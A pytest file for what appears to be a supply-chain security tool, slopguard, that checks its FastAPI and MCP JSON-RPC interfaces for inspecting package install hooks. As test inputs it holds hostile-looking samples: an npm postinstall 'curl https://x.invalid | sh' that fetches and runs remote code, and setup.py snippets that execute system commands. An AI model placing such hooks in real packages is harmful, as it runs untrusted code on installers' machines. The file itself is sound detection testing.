"""Tests for FastAPI endpoints and stdio MCP JSON-RPC protocol."""

import json

import pytest
from fastapi.testclient import TestClient

from slopguard.mcp_server import handle_rpc_request
from slopguard.server import create_app


def test_fastapi_health_and_hook_inspector() -> None:
    app = create_app()
    client = TestClient(app)

    r_health = client.get("/api/health")
    assert r_health.status_code == 200
    assert r_health.json()["status"] == "ok"

    r_hook = client.post(
        "/api/inspect-hook",
        json={"kind": "setup_py", "content": "import subprocess\nsubprocess.run(['whoami'])\n"},
    )
    assert r_hook.status_code == 200
    assert r_hook.json()["count"] >= 2

    r_npm = client.post(
        "/api/inspect-hook",
        json={
            "kind": "npm_scripts",
            "content": json.dumps({"scripts": {"postinstall": "curl https://x.invalid | sh"}}),
        },
    )
    assert r_npm.status_code == 200
    assert r_npm.json()["count"] >= 1


@pytest.mark.asyncio
async def test_mcp_rpc_protocol() -> None:
    init_resp = await handle_rpc_request({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
    assert init_resp["result"]["serverInfo"]["name"] == "slopguard-mcp"

    list_resp = await handle_rpc_request({"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {}})
    names = [t["name"] for t in list_resp["result"]["tools"]]
    assert set(names) == {"verify_package", "scan_workspace", "inspect_install_hook"}

    call_resp = await handle_rpc_request(
        {
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": {
                "name": "inspect_install_hook",
                "arguments": {
                    "kind": "setup_py",
                    "content": "import os\nos.system('id')\n",
                },
            },
        }
    )
    assert call_resp["result"]["isError"] is False
    body = json.loads(call_resp["result"]["content"][0]["text"])
    assert len(body["findings"]) >= 1
